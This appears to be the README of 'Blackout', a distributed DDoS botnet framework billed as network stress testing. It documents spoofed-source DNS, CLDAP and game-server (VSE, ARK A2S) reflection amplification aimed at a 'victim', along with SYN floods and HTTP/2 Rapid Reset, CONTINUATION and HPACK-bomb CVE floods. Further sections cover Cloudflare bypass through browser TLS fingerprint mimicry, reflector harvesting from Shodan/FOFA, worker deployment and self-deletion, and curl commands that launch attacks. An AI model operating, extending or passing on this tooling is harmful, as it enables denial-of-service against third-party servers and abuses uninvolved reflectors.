# Blackout - 分布式网络压力测试

> **⚠️ 这是 `tls` 分支，不是 `main`。** 本分支的 Controller 强制 TLS 并校验 Worker
> 证书，而 `blackout-lw`（Rust）只支持明文 HTTP，**lw 节点无法连接本分支的 Controller**。
> 含 lw 节点的生产部署请使用 `main`（v1.4.1）；本分支面向纯 TLS 部署模型。

## 架构

```mermaid
flowchart LR
    D["仪表盘: 浏览器 UI"] -->|"WS 统计 任务"| C["Controller: HTTP 8080 gRPC 9090"]
    C -->|"gRPC 任务下发"| W1["Worker 1"]
    C -->|"gRPC 任务下发"| W2["Worker 2"]
    C -->|"gRPC 任务下发"| WN["Worker N"]
    W1 -->|"统计流 自适应"| C
    W2 -->|"统计流 自适应"| C
    WN -->|"统计流 自适应"| C
```

- **Controller**：gRPC 服务端 + REST API + WebSocket + Web UI  
- **Worker**：gRPC 客户端，向 Controller 注册后执行攻击任务  
- **仪表盘**：基于 Alpine.js 的单页应用，WebSocket 实时推送，中英文切换  

### 🛰 轻量伪造 Worker（路由器/小型设备）

> **如果你的节点是路由器、软路由等低性能设备，请使用 [blackout-lw](https://github.com/2476818641/lw-worker)（Rust 独立版本）**，不要使用本仓库的 Go worker。

- **blackout-lw**（Rust，单二进制 <750KB）：为 OpenWrt 路由器/低性能设备设计，执行 **DNS 反射放大**（UDP 伪源，优先）与 **伪源 TCP SYN 洪水**（无反射任务可派时回退），支持 x86_64 / armv7 / aarch64 / **mipsel**（MT7620/MT7628 等）
- 通过 HTTP 轮询接入 Controller（仪表盘节点列表可切换 **Go / LW** 视图，LW 节点带 ⚡ 标记）
- 与 Go worker **混布互补**：LW 节点只承接其支持的任务（反射 → TCP SYN），常规任务只派 Go 节点

---

## 快速开始

> **推荐使用 Linux**，功能最完整（支持 IP 欺骗、原始套接字、更高性能）。  
> Windows 支持所有攻击方式，但不支持 IP 欺骗。

### 1. 编译

```bash
# Linux（主推平台）— Controller 注入版本标签与仓库地址（云更新默认目标）
GOOS=linux GOARCH=amd64 CGO_ENABLED=0 go build \
  -ldflags="-s -w -X main.buildVersion=v1.4.0 -X main.gitRepo=2476818641/Blackout" \
  -o dist/controller-linux-amd64 ./cmd/controller/
GOOS=linux GOARCH=amd64 CGO_ENABLED=0 go build -ldflags="-s -w" \
  -o dist/worker-linux-amd64 ./cmd/worker/

# Windows（功能受限：不支持 IP 欺骗，纯 Go 无需 CGO）
GOOS=windows GOARCH=amd64 go build \
  -ldflags="-s -w -X main.buildVersion=v1.4.0 -X main.gitRepo=2476818641/Blackout" \
  -o dist/controller-windows-amd64.exe ./cmd/controller/
GOOS=windows GOARCH=amd64 go build -ldflags="-s -w" \
  -o dist/worker-windows-amd64.exe ./cmd/worker/
```

`-ldflags="-s -w"` 去除调试符号，减小体积（controller ~17MB，worker ~12MB）。
`-X main.buildVersion` 标记 Controller 自身版本（作为云更新的默认目标版本，保证 Worker 与
Controller 版本一致）；`-X main.gitRepo` 启用默认 GitHub Release 下载地址。
**推荐直接使用 GitHub Actions 发布**：打标签 `vX.Y.Z` 自动编译四个平台并用 UPX 压缩，
产物发布到 Releases，可直接用于云更新。

### 2. 启动 Controller

```bash
./controller -grpc :9090 -http :8080
```

首次运行提示输入 Steam API Key（可选，启用游戏服务器池自动刷新）：

```
Steam Web API Key not found.
Get one at: https://steamcommunity.com/dev/apikey
Enter your key (or press Enter to skip):
```

输出：
```
Admin Token:  a1b2c3d4e5f6...  ← 用于登录仪表盘
Worker Token: 7890abcdef12...  ← 分发给 Worker 节点使用
```

浏览器打开 `https://<controller-host>:8080`，使用证书覆盖的域名或 IP，并用 **Admin Token** 登录。
`/pool` — 反射器池管理（Steam 自动导入 + 手动添加）。

### 3. 启动 Worker

```bash
# 控制端使用受信任的 TLS 证书
./worker -c <controller-domain>:9090 -token <worker-token>

# 启用 L7 代理支持
./worker -c <controller-ip>:9090 -token <worker-token> -proxy

# 非 root 服务器：后台运行（免 nohup，日志: data/worker.log）
./worker -c <controller-ip>:9090 -token <worker-token> -daemon

# 安装为系统服务（开机自启）
sudo ./worker -c <controller-ip>:9090 -token <worker-token> -install
```

Controller 启动前要求工作目录下的 `data/cert/server.crt` 和 `data/cert/server.key`
有效且匹配。请通过 HTTPS 打开面板。快速上线默认使用 Worker 的系统信任库，填写的域名
须由证书覆盖，且所有 DNS 地址都须匹配控制端探测到的公网 IP。

私有 CA 环境可将根 CA 加入各 Worker 主机的信任库，或传入 `-controller-ca /path/to/root-ca.pem`。
续签叶证书时继续使用受信任的 CA。已配置 `-controller-cert-sha256` 的 Worker 应在续签前
迁移到 CA 验证。在 Linux 上写好新证书和私钥后，向 Controller 发送 `SIGHUP` 触发热更新。
校验失败时继续使用上一张证书。Worker 的 `-allow-plaintext` 仅用于连接旧版 Controller。

> **blackout-lw 节点仍是明文 HTTP**。TLS-only 的 Controller 前面需要一段 TLS 终止
> 才能接入 `/api/lw/*`（或等 lw 版本支持 TLS）。Go worker 自 v1.4.2 起支持证书校验，
> Rust worker 尚不支持。

**Worker 自动检测：**
- 公网 IP 并生成节点 ID（如 `1-2-3-4-node1`）
- 通过 `api.ip.cc` 检测地理位置（如 CN, US, SG）
- 自动启用本地反射器池
- 拉取 Steam VSE 池并并发测试（200协程）

**可用参数：**
- `-c` — Controller 地址（必需）
- `-token` — Worker 认证令牌（必需）
- `-proxy` — 从 Controller 拉取 L7 代理（可选）
- `-install` — 安装为 systemd/Windows 服务（可选）
- `-daemon` — 免 nohup 后台运行（可选，适合非 root 小机器；日志 `data/worker.log`、PID `data/worker.pid`）
- `-http-port` — Controller HTTP 端口（默认 8080；Controller 使用非默认 HTTP 端口时必须指定）
- `-controller-ca` — 控制端 TLS 的 PEM CA 证书
- `-controller-cert-sha256` — 固定控制端 TLS 证书 SHA-256 指纹（64 位十六进制）
- `-allow-plaintext` — 无 TLS 控制端的显式明文选项（不能与 CA 或指纹并用）

**默认行为：**
- 带宽：无限制，Controller 断开时自动降级节流
- 本地反射器池：默认启用
- 地理优化：DNS 反射器优先同国家
- 定期重测：每 3 小时，连续 3 次失败自动移除节点

---

## Worker 保护机制

Worker 内置多重自我保护，防止大流量攻击时控制通道被淹没：

| 机制 | 触发条件 | 行为 |
|-----------|----------|----------|
| **心跳熔断** | gRPC 心跳连续失败 | 1次→监控, 2次→带宽减半, 3次→降至1Mbps, 4+次→0.1Mbps。恢复后自动复原 |
| **上报降频** | 心跳延迟 > 1s | 上报间隔 500ms → 1s → 2s。每 3s 自动调回 |
| **全局带宽限制** | Controller 断开时自动降级 | 为重连预留带宽，同时通过本地反射器池维持攻击 |
| **gRPC Keepalive** | 始终启用 | 10s ping / 5s timeout。断开 <10s 检测 |
| **系统负载上报** | 每 3s 心跳 | CPU% + 内存 MB 发送给 Controller，仪表盘节点列表可见 |
| **自动线程调优** | 每 15s | CPU >80% → 带宽缩至 70%; CPU <40% → 带宽扩至 130%。熔断降级期间暂停 |
| **反射器缓存** | 攻击启动时 | 本地缓存反射器列表；检查 `/api/reflectors/version` 后决定是否重新拉取 |
| **本地反射器池** | 启动时自动启用 | Worker 维护本地 SQLite 数据库，存储已测试反射器。质量评分：成功率 40% + 延迟 30% + 放大倍数 20% + 稳定性 10% |
| **热池动态替换** | 攻击进行中 | 实时监控反射器失败。每 30 秒检查，将失败次数 ≥10 的节点从备用池替换 |
| **地理优化** | 自动检测位置 | DNS 反射器优先同国家。VSE 使用全球池。延迟从 200-800ms 降至 20-150ms |
| **系统负载上报** | 每次心跳(3s) | CPU% + 内存 MB 上报 Controller，仪表盘可见 |
| **自动线程调优** | 每 15s | CPU>80% → 降至70%带宽；CPU<40% → 升至130%。熔断降级期间自动暂停，避免覆盖降级带宽 |
| **反射器缓存** | 攻击启动时 | 本地缓存反射器列表；版本变化时自动更新 |

---

## 攻击方式

### 组合攻击（新增）
同时对单个目标执行多种攻击方式。所有子攻击共享同一目标和持续时间，同时启动，统计聚合。

```
目标: ark-server:27015
持续时间: 60s
子攻击:
  ├── vse_reflector    线程=200  包大小=1400
  ├── dns_reflector    线程=200  包大小=512
  └── tcp_syn_spoof    线程=500  包大小=1200
```

### VSE 放大攻击
```
目标：游戏服务器:27015
请求：25 字节（A2S_INFO 查询）
响应：200-4000 字节 → 10x-160x 放大倍数
```

### VSE 反射器放大（仅 Linux — IP 欺骗）
```
Worker → [伪造源IP=受害者] → 反射器 → [259B 响应] → 受害者
需要：Linux + root，反射器池已加载
```

### DNS 反射放大（仅 Linux — IP 欺骗）
```
Worker → [伪造源IP=受害者] → DNS 解析器 → [大响应包] → 受害者
需要：Linux + root，DNS 解析器池已加载
```

### CLDAP 反射放大（仅 Linux — IP 欺骗）
```
Worker → [伪造源IP=受害者] → CLDAP 服务器 → [39字节查询 → 1000-6000+字节响应] → 受害者
放大倍数：25x-150x
需要：Linux + root，CLDAP 服务器池已加载
```

### 四层攻击
| 方法 | 类型 | 说明 |
|--------|------|-------------|
| `udp_stdhex` | UDP | 0xDEADBEEF 头 + 随机填充 |
| `udp_plain` | UDP | 全 'A' 填充 |
| `udp_bypass` | UDP | 10 组随机载荷轮换 |
| `udp_burst` | UDP | 5 连发，间隔 100ms |
| `tcp_syn` | TCP | 半开连接洪泛 |
| `tcp_syn_spoof` | TCP | SYN 洪泛 + 随机伪造源IP（仅 Linux，原始套接字，每线程复用 fd） |
| `tcp_ack` | TCP | 连接后每条发送 50 个 ACK 载荷 |
| `tcp_connect` | TCP | 完整连接并立即关闭 |
| `tcp_tcpbypass` | TCP | TCP bypass 洪泛，载荷轮换 |
| `cldap_reflector` | UDP 放大 | CLDAP 反射放大（39字节查询，25x-150x 放大，仅 Linux） |

### 七层攻击
| 方法 | 说明 |
|--------|-------------|
| `http_flood` | HTTP GET 洪水 —— RAW 连续写入（fire-and-forget，不读响应，吞吐不受 RTT 限制；每线程 4 连接并行） |
| `post_flood` | POST 洪水（随机 body，大小由包大小控制，默认 512B，打业务处理层；同样 RAW 连续写入） |
| `http2_flood` | HTTP/2 洪水 —— 管道化并发流（每线程 48 个在途流，真正利用多路复用；https 走 ALPN，http:// 用明文 h2c） |
| `http2_reset` | HTTP/2 Rapid Reset（CVE-2023-44487）：HEADERS→RST 流级轰炸，**目标 CPU 消耗型**；每线程 4 连接并行，失败自动重连 |
| `http2_continuation` | HTTP/2 CONTINUATION Flood（CVE-2024-27316/27983/45288）：未结束 header block 无限扩展，打内存累积；对修复版仍有帧处理压力 |
| `http2_bomb` | HTTP/2 HPACK Bomb（CVE-2026-49975/47774）：动态表索引引用放大（16KB 帧 → 65MB 解压）；**自动门控**——指纹判定 IIS/未修复版本才全力 bomb，否则降级 CONTINUATION |
| `https_bypass` | HTTPS GET 走代理 —— **uTLS Chrome TLS 指纹**（ClientHello 与真实 Chrome 逐字节一致，JA3 对齐；ALPN 固定 http/1.1 消除 Go h2 指纹维度）+ 每客户端独立 Cookie 会话（`__cf_bm`/`cf_clearance` 连续性）+ 完整 sec-ch-ua / sec-fetch-* 头；每线程 3 客户端轮换（各自独立代理+会话），死代理 3 连败即换 |

> **攻击分工**：UDP 系列打满**带宽**；TCP/L7 系列（Rapid Reset、CONTINUATION、游戏协议洪水）消耗**目标 CPU/资源**。
> 用**组合攻击**同时上（如 `udp_stdhex` 高线程 + `http2_reset` 中线程），可把目标的带宽与 CPU 同时打满。

### 游戏专项
| 游戏 | 默认端口 | 推荐攻击 |
|------|-------------|----------------|
| CS:GO / Apex | 27015 | VSE 放大 |
| Rust | 28015 | VSE 放大 |
| Minecraft | 25565 | TCP 握手 / 登录 |
| PUBG / ARK / Fortnite | 27015 | Game UDP Spam（带前缀） |

**ARK 智能攻击**（`game_udp` + game=ARK，方法列表不变）：
- **支持 IP 伪造** → A2S PLAYER(0x55)/RULES(0x56) **反射放大**：攻击启动时实测每个反射器（免 challenge 直打 5B 查询 / 需 challenge 预取后发 9B），伪源洪泛；80 人服 PLAYER 响应 split 2 包 ≈2.8KB/查询，**放大比约 300x**；每 30s 刷新 challenge，连续失败自动剔除反射器
- **不支持 IP 伪造 / 目标非 IPv4 / 无池** → **直连两段式查询风暴**：worker 自收发 challenge（绝不伪源打自己），持续打服务器 CPU（协议解析）与上行（响应挤占游戏包），15s 刷新 challenge

---

## Web 仪表盘

### 登录
输入 Controller 启动时打印的 **Admin Token**。

### 新建攻击
1. 选择攻击方法（或选 **组合攻击** 同时执行多种）
2. 填入目标（`IP:端口` 或 URL）
3. 组合攻击模式：添加子攻击，每个可独立配置线程/包大小/速率限制
4. 设置持续时间 / 线程数 / 包大小
5. 点击 **Start Attack**

所有已连接的 Worker 将同时接收并执行该任务。任务创建后处于 `pending` 状态，
Controller 在各 Worker 心跳时逐个派发；当所有在线 Worker 都已领取后任务翻转为 `running`。
若某个尚未领取的 Worker 在派发期间掉线，离线检测（5s）会自动重新评估并翻转，避免任务卡在 `pending`。

### 语言切换
点击页面头部 **[EN]** / **[中文]** 按钮切换中英文界面，偏好自动保存至 localStorage。

### L7 侦察与攻击推荐
对目标做一次轻量探测（HTTP/2 ALPN/h2c 支持、Server/X-Powered-By 响应头、TLS 签发者、
CVE 版本表），返回**按优先级排序的攻击推荐**：
- 目标存在 **HPACK Bomb / Rapid Reset / CONTINUATION** 脆弱点 → 对应 CVE 攻击排最前
  （bomb 有服务端自动门控兜底，误判自动降级）
- 否则推荐三种不依赖 RTT 的流量型攻击（`http_flood` / `post_flood` / `http2_flood`）
- 每条推荐带预填参数（线程/时长）与理由，一键发起走原有确认弹窗；
  `http://` 目标在 80 端口探测不到 h2 时自动补一次 443 ALPN 探测，避免漏掉 h2 CVE 推荐

### VSE 扫描器
扫描 Source Engine（A2S_INFO）游戏服务器，支持：
- **单 IP**：起始 IP 和结束 IP 填相同值
- **范围扫描**：填入不同的起始/结束 IP

结果展示服务器名称、游戏、地图、玩家数、VAC 状态和响应大小。  
点击结果的 **Attack** 按钮可自动填充目标并切换为 VSE 方式。

### 代理管理器
在线编辑全局代理文件，格式：
```
# HTTP 代理
192.168.1.1:8080
http://user:pass@proxy.example.com:3128

# SOCKS5 代理
socks5://user:pass@socks.example.com:1080
```
点击 **Save** 持久化。Worker 使用 `--proxy controller` 参数可自动拉取。

### Worker 启动命令 / 快速上线
配置**云存储 URL**（worker 二进制直链），勾选可选参数（`-proxy` 拉取 L7 代理 /
`-install` 安装自启动服务 / `-daemon` 后台运行），仪表盘自动拼接控制器地址 + worker
令牌生成一行下载即跑的命令。`-install` 与 `-daemon` 互斥。配置持久化在
`data/deploy_storage_url.txt`。

命令**全自动拼接**：Controller 公网 IP 自动探测并缓存（1 小时）、gRPC/HTTP 端口从监听
地址推导、worker 令牌从 `data/auth/worker.token` 读取。支持 **curl / wget** 下载方式切换，
一键**复制**按钮。`-install` 命令自动用 `sudo bash -c` 包装并在安装后立即启动服务。

### 检查更新（云升级）
仪表盘面板查询 GitHub 最新 Release（版本对比 + 更新说明 + 跳转链接 + 版本列表），
**不会自动更新，由你选择**：
- **整体升级** — 先设置 Worker 云更新目标（约 60s 自动更新），再升级 Controller 自身
  （下载 → 校验 → 替换 → 重启）
- **更新 Controller** — 仅升级 Controller
- **更新 Workers** — 设置全部 Worker 自动更新
- 版本下拉列出所有 Release（含日期），支持**回退到旧版本**

可选配置 **GitHub Token**（速率限制从 60/小时 提升到 5000/小时，并解锁版本列表），
持久化在 `data/github_token.txt`。

### 云更新 Worker
Worker 每 60s 轮询 `/api/deploy/version`。目标版本与当前不同时自动下载新二进制
（配置了 ghproxy 前缀时经代理加速），校验（ELF/PE 魔数 + 大小），原子替换（`.bak`
回滚），重启（Linux 用 `syscall.Exec` 保持 PID）。默认下载地址 = 当前构建标签的
GitHub Release（按平台选二进制：worker-linux-amd64 / worker-windows-amd64.exe），
自动拼接 `https://cf.liuass.eu.org/ghproxy/` 前缀供受限网络使用。

### 节点管理
- **踢出节点** — 停止攻击、写 `data/kicked` 标记、停用 systemd 服务/计划任务、
  删除自身二进制并退出。被踢 ID 注册会被 Controller 拒绝；删除 `data/kicked` 可重新启用
- **IP 伪造标记** — 每个节点显示伪造能力（支持 / 不支持 / 检测中）。探测结果按 IP
  缓存到 `data/spoof_cache.json`：同 IP 重新上线直接复用，跳过重复探测
- **目标节点选择** — 创建任务时可选参与节点（默认全部）。弹窗选择器支持按
  ID / IP / 地区搜索；清空选择 = 全部节点

### 反射器池管理（`/pool`）
独立的游戏反射器池管理页面。每个游戏标签页（ARK / CS2 / Rust / 其他）包含：
- **Steam 条目**：通过 Steam Web API 每 6 小时自动刷新（需 `data/steam_api.key`）
- **手动条目**：粘贴 `IP:端口` 列表（FOFA/Shodan 导出），添加时自动扫描验证
- **测试清理**：UDP 验证手动条目，自动剔除失效服务器
- 向"其他"池添加条目可自动按游戏类型分类

### 部署在 CDN / Cloudflare 之后

面板已内置显式缓存策略，边缘缓存既不会返回过期界面，也不会缓存带权限的数据。
浏览器维度（`Cache-Control`）与边缘维度（`CDN-Cache-Control`，RFC 9211）分别声明：

| 路径 | `Cache-Control`（浏览器） | `CDN-Cache-Control`（边缘） |
|---|---|---|
| `/`、`/pool`（HTML） | `no-cache` + 强 `ETag` | `no-store` |
| `/vendor/*?v=…`（带内容版本） | `public, max-age=31536000, immutable` | `public, max-age=31536000` |
| 其他静态资源 | `public, max-age=86400, stale-while-revalidate=86400` | `public, max-age=604800` |
| `404` | `no-store` | `no-store` |
| `/api/*`、`/ws` | `no-store` + `Vary: Authorization` | `no-store` |

HTML 行意味着发布新版本后刷新页面立即生效、**无需清边缘缓存**（命中 304 只需几百字节）。
404 行是实战教训：Cloudflare 默认会把 404 也缓存数小时，某个资源在新版本部署前被访问过
（例如 `/vendor/*`），部署后客户端仍会持续拿到被缓存的 404。

所有响应同时带上 `Content-Security-Policy`、`X-Content-Type-Options: nosniff`、
`Referrer-Policy: no-referrer`、`Permissions-Policy`、`X-Frame-Options: DENY`。
CSP **不允许任何外部脚本源**：前端依赖已自托管（`web/static/vendor/`，见其 README），
不再从公网 CDN 拉取——内网/断网可用、无第三方供应链风险、同源可长缓存。

与 Cloudflare 的配合：
- **Caching → Configuration → Caching Level** 选 *Standard*（API 值即 `aggressive`），
  查询串仍参与缓存键，`?v=` 版本化有效；
- **Browser Cache TTL** 选 *Respect Existing Headers*，或选一个**大于**源站 `max-age`
  的值（CF 只在源站值更短或缺失时才覆盖）。默认 4 小时对本项目资源没有影响；
- **不要**对 `/api/*` 开 "Cache Everything"；为静态资源写 Cache Rule 时让源站头优先。
  按上面的响应头，发版无需 purge；但如果配置了"忽略源站头 + Cache Everything"，
  则需 purge `/` 与 `/pool`。
- **WAF 必须放行机器流量**：对非浏览器 UA 做挑战（面板常见加固）会同时拦掉经 CDN
  域名接入的 worker 与 lw 节点。请让 `/api/lw/*`、`/api/deploy/*`、
  `/api/reflectors/*`、`/api/worker/*`、`/api/tasks/complete`、`/api/pools`、
  `/api/proxy`、`/api/dnsamp`、`/ws` 免于托管挑战，否则 `blackout-lw` 节点会静默
  注册/心跳/上报失败。

---

## CLI 模式

```bash
# 创建组合攻击任务
curl -X POST https://localhost:8080/api/tasks \
  -H "Authorization: Bearer <admin-token>" \
  -H "Content-Type: application/json" \
  -d '{"target":"1.2.3.4:27015","method":"combo","duration":60,
       "sub_attacks":[
         {"method":"vse_reflector","threads":200,"packet_size":1400},
         {"method":"dns_reflector","threads":200,"packet_size":512},
         {"method":"tcp_syn_spoof","threads":500,"packet_size":1200}
       ]}'

# 创建单个攻击任务
curl -X POST https://localhost:8080/api/tasks \
  -H "Authorization: Bearer <admin-token>" \
  -H "Content-Type: application/json" \
  -d '{"target":"1.2.3.4:27015","method":"vse","duration":60,"threads":20}'

# 指定参与节点攻击（workers 为空 = 全部在线节点）
curl -X POST https://localhost:8080/api/tasks \
  -H "Authorization: Bearer <admin-token>" \
  -H "Content-Type: application/json" \
  -d '{"target":"1.2.3.4:27015","method":"udp_stdhex","duration":60,"threads":20,
       "workers":["1-2-3-4-node1","5-6-7-8-node1"]}'

# 踢出节点（停止攻击、自删除、防自动重启）
curl -X POST https://localhost:8080/api/nodes/1-2-3-4-node1/kick \
  -H "Authorization: Bearer <admin-token>"

# 撤销踢出（在 worker 退出前）
curl -X DELETE https://localhost:8080/api/nodes/1-2-3-4-node1/kick \
  -H "Authorization: Bearer <admin-token>"

# 检查更新（版本对比 + 说明 + 链接）
curl https://localhost:8080/api/update/check \
  -H "Authorization: Bearer <admin-token>"

# 配置 GitHub Token（5000次/小时 + 版本列表）
curl -X PUT https://localhost:8080/api/update/token \
  -H "Authorization: Bearer <admin-token>" \
  -H "Content-Type: application/json" \
  -d '{"token":"ghp_..."}'

# 整体升级（先 Workers 后 Controller）到指定版本
curl -X POST "https://localhost:8080/api/update/all?version=v1.4.0" \
  -H "Authorization: Bearer <admin-token>"

# 创建 TCP SYN 伪造源IP 攻击（仅 Linux）
curl -X POST https://localhost:8080/api/tasks \
  -H "Authorization: Bearer <admin-token>" \
  -H "Content-Type: application/json" \
  -d '{"target":"1.2.3.4:27015","method":"tcp_syn_spoof","duration":60,"threads":200}'

# 扫描单个 IP
curl -X POST https://localhost:8080/api/scan \
  -H "Authorization: Bearer <admin-token>" \
  -H "Content-Type: application/json" \
  -d '{"ip":"202.189.4.160","port":27015}'

# 扫描 IP 段
curl -X POST https://localhost:8080/api/scan \
  -H "Authorization: Bearer <admin-token>" \
  -H "Content-Type: application/json" \
  -d '{"start_ip":"192.168.1.1","end_ip":"192.168.1.254","port":27015,"concurrency":50}'

# 列出所有游戏池
curl https://localhost:8080/api/pools -H "Authorization: Bearer <admin-token>"

# 强制刷新某个游戏的 Steam 池
curl -X POST https://localhost:8080/api/pools/ark/refresh \
  -H "Authorization: Bearer <admin-token>"

# 添加手动条目（自动扫描验证）
curl -X POST https://localhost:8080/api/pools/other/add \
  -H "Authorization: Bearer <admin-token>" \
  -H "Content-Type: application/json" \
  -d '["1.2.3.4:27015","5.6.7.8:27016"]'

# 检查反射器池版本（缓存用）
curl https://localhost:8080/api/reflectors/version \
  -H "Authorization: Bearer <admin-token>"
```

---

## 项目结构

```
ds/
├── cmd/
│   ├── controller/main.go    # Controller 入口
│   └── worker/main.go        # Worker 入口
├── internal/
│   ├── attack/
│   │   ├── attack.go         # 攻击引擎（VSE、L4、L7、游戏专项）
│   │   ├── combo.go          # ComboSession: 多方法同时攻击聚合
│   │   ├── tcp_syn_spoof.go  # TCP SYN 随机伪造源IP
│   │   ├── spoof_linux.go    # IP 欺骗原始套接字（UDP/TCP，仅 Linux）
│   │   ├── spoof_other.go    # IP 欺骗空实现（Windows）
│   │   ├── sendmmsg_linux.go # Linux sendmmsg 批量 UDP 发送
│   │   ├── sendmmsg_other.go # 非 Linux 平台逐包发送回退
│   │   ├── udp_raw_linux.go  # UDP 原始套接字 fd 提取
│   │   ├── socks5udp.go      # SOCKS5 UDP 中继（代理扫描）
│   │   ├── steam.go          # Steam Web API 服务器发现
│   │   ├── proxy.go          # HTTP/HTTPS/SOCKS5 代理管理
│   │   ├── hot_pool.go       # 热反射器池（攻击中动态替换）
│   │   └── ratelimiter_test.go # 速率限制器单元测试
│   ├── controller/
│   │   ├── controller.go     # gRPC + REST + WebSocket 服务
│   │   ├── self_update.go    # 更新检测 + Controller 自更新 + GitHub Token
│   │   ├── self_update_unix.go # syscall.Exec 重启（Linux）
│   │   ├── self_update_windows.go # spawn 重启（Windows）
│   │   ├── shodan.go         # Shodan API DNS 发现集成
│   │   ├── spoof_probe.go    # UDP 欺骗探针监听 + 按 IP 伪造缓存
│   │   └── tls.go            # 强制 TLS 与证书热更新
│   ├── worker/
│   │   ├── worker.go         # gRPC 客户端 + 任务执行 + 自启动 + 踢出
│   │   ├── update.go         # 云自更新（下载/校验/替换/重启）
│   │   ├── update_unix.go    # syscall.Exec 重启（Linux）
│   │   ├── update_windows.go # spawn 重启（Windows）
│   │   ├── bandwidth.go      # Linux 网卡带宽自动检测
│   │   ├── local_pool.go     # Worker 本地 SQLite 反射器缓存
│   │   ├── location.go       # 通过 api.ip.cc 检测地理位置
│   │   ├── spoof_probe.go    # Worker 端 IP 欺骗能力探测 + 缓存查询
│   │   ├── sysinfo_linux.go  # Linux CPU/内存 使用率采集
│   │   └── sysinfo_windows.go# Windows CPU/内存 使用率采集
│   ├── reflector/
│   │   └── pool.go           # 游戏反射器池管理
│   └── proto/
│       ├── attack.proto      # Protobuf 服务定义
│       ├── attack.pb.go
│       └── attack_grpc.pb.go
├── web/
│   ├── embed.go              # Go embed 静态文件嵌入
│   └── static/
│       ├── index.html        # Alpine.js 仪表盘 SPA（中英双语）
│       └── pool.html         # 反射器池管理页面（中英双语）
├── .github/workflows/release.yml # 打标签自动编译 + UPX 压缩 + 发布 Release
├── data/                     # 运行时文件（自动创建）
│   ├── auth/
│   │   ├── admin.token
│   │   └── worker.token
│   ├── steam_api.key         # Steam Web API 密钥（可选）
│   ├── shodan_config.json    # Shodan API 配置
│   ├── reflectors.db         # SQLite 反射器池
│   ├── deploy_update.json    # 云更新目标 {version,url}
│   ├── deploy_storage_url.txt # 快速上线存储 URL
│   ├── github_token.txt      # GitHub Token（可选，5000次/小时）
│   ├── spoof_cache.json      # 按 IP 的伪造能力缓存
│   ├── dns_amp_domain.txt    # 自定义 DNS 放大域名
│   ├── dns_amp_domains.txt   # DNS 放大域名列表
│   └── proxies.txt           # 全局代理列表
├── dist/                     # 预编译产物（-ldflags="-s -w"）
│   ├── controller-windows-amd64.exe
│   ├── worker-windows-amd64.exe
│   ├── controller-linux-amd64
│   ├── worker-linux-amd64
│   └── data/                 # 绑定的运行时数据
├── go.mod
├── go.sum
├── README.md
└── README_CN.md
```

---

## 操作系统支持

> Linux 为首选平台。所有功能可用，包括 IP 欺骗（需 root）。

| 功能 | Linux | Windows |
|---------|-------|---------|
| IP 欺骗（UDP + TCP SYN） | ✓（root） | ✗ |
| VSE 攻击 | ✓ | ✓ |
| 四层 UDP/TCP | ✓ | ✓ |
| 七层 HTTP/HTTPS | ✓ | ✓ |
| 代理（SOCKS5） | ✓ | ✓ |
| 带宽自动检测 | ✓ | ✗ |
| 系统负载上报 | ✓ | ✓ |
| 自启动 | systemd | schtasks |

---

## API 参考

| 接口 | 方法 | 认证 | 说明 |
|----------|--------|------|-------------|
| `/api/auth` | POST | 无 | 使用 Token 登录，返回角色 |
| `/api/nodes` | GET | Bearer | 列出已连接的 Worker 节点（含 CPU/内存/伪造标记） |
| `/api/nodes/:id/kick` | POST | Bearer | 踢出节点（自退出+删除二进制，拒绝重新注册） |
| `/api/nodes/:id/kick` | DELETE | Bearer | 撤销踢出（worker 退出前） |
| `/api/tasks` | GET | Bearer | 列出所有任务 |
| `/api/tasks` | POST | Bearer | 创建攻击任务（支持 `sub_attacks` 组合、`workers` 指定节点） |
| `/api/tasks/:id/stop` | POST | Bearer | 停止运行中的任务 |
| `/api/stats` | GET | Bearer | 聚合实时统计（PPS、BPS、包数） |
| `/api/scan` | POST | Bearer | VSE/DNS/CLDAP 服务器扫描（单 IP 或 IP 段） |
| `/api/proxy` | GET | Bearer | 获取全局代理文件内容 |
| `/api/proxy` | PUT | Bearer | 更新全局代理文件 |
| `/api/pools` | GET | Bearer | 列出游戏池及计数 |
| `/api/pools/{game}` | GET | Bearer | 列出池中条目 |
| `/api/pools/{game}/add` | POST | Bearer | 添加手动条目（自动扫描） |
| `/api/pools/{game}/refresh` | POST | Bearer | 从 Steam API 刷新 |
| `/api/pools/{game}/test` | POST | Bearer | 测试手动条目并清理失效 |
| `/api/reflectors/all` | GET | Bearer | 攻击用合并目标列表 |
| `/api/reflectors/version` | GET | Bearer | 池版本哈希+计数（Worker 缓存用） |
| `/api/templates` | GET/POST/DELETE | Bearer | 攻击模板 CRUD |
| `/api/deploy/config` | GET/PUT | Bearer | 快速上线云存储 URL 配置 |
| `/api/deploy/command` | GET | Bearer | 生成部署命令（`tool=curl\|wget`、`proxy=1`、`install=1`、`daemon=1`） |
| `/api/deploy/update` | PUT/GET | Admin | 设置 Worker 云更新目标 `{version,url}`（`clear:true` 清除） |
| `/api/deploy/version` | GET | Bearer | Worker 轮询的更新目标（未设置 URL 时按平台返回 GitHub 地址） |
| `/api/update/check` | GET | Bearer | 检查 GitHub 新版本（对比+说明+链接+版本列表） |
| `/api/update/token` | GET/PUT | Admin | 管理 GitHub Token（5000次/小时，解锁版本列表） |
| `/api/update/controller` | POST | Admin | 升级 Controller 自身（`?version=` 指定标签） |
| `/api/update/workers` | POST | Admin | 设置 Worker 自动更新（`?version=` 指定标签） |
| `/api/update/all` | POST | Admin | 整体升级：先 Workers 后 Controller |
| `/api/worker/spoof-probe` | POST | Bearer | 伪造探测注册（Worker） |
| `/api/worker/spoof-probe/result` | GET | Bearer | 伪造探测结果轮询（Worker） |
| `/api/worker/spoof-status` | POST | Bearer | Worker 上报伪造结果（按 IP 缓存） |
| `/api/worker/spoof-cache` | GET | Bearer | 查询按 IP 的伪造缓存（重上线跳过探测） |
| `/api/logs` | GET | Bearer | 攻击日志历史 |
| `/api/logs/export` | GET | Bearer | CSV 导出 |
| `/ws` | WS | query | 仪表盘实时数据推送 |

---

<details>
<summary><b>代码流程图</b>（点击展开）</summary>

### 1. Controller 启动流程

```mermaid
flowchart TD
    A["main.go: flag.Parse()"] --> B["ensureSteamKey()"]
    B --> C["controller.New()"]
    C --> D["loadOrGenerate: admin.token"]
    C --> E["loadOrGenerate: worker.token"]
    C --> F["os.ReadFile: proxies.txt"]
    C --> G["reflector.InitAllPools()"]
    D --> H["ctrl.Start()"]
    E --> H
    F --> H
    G --> H
    H --> I["grpc.NewServer()"]
    I --> J["srv.Serve(:9090)"]
    H --> K["watchOfflineNodes: 5s 定时"]
    H --> L["cronSteamRefresh: 每 6h"]
    H --> M["cronManualTest: 每 1h"]
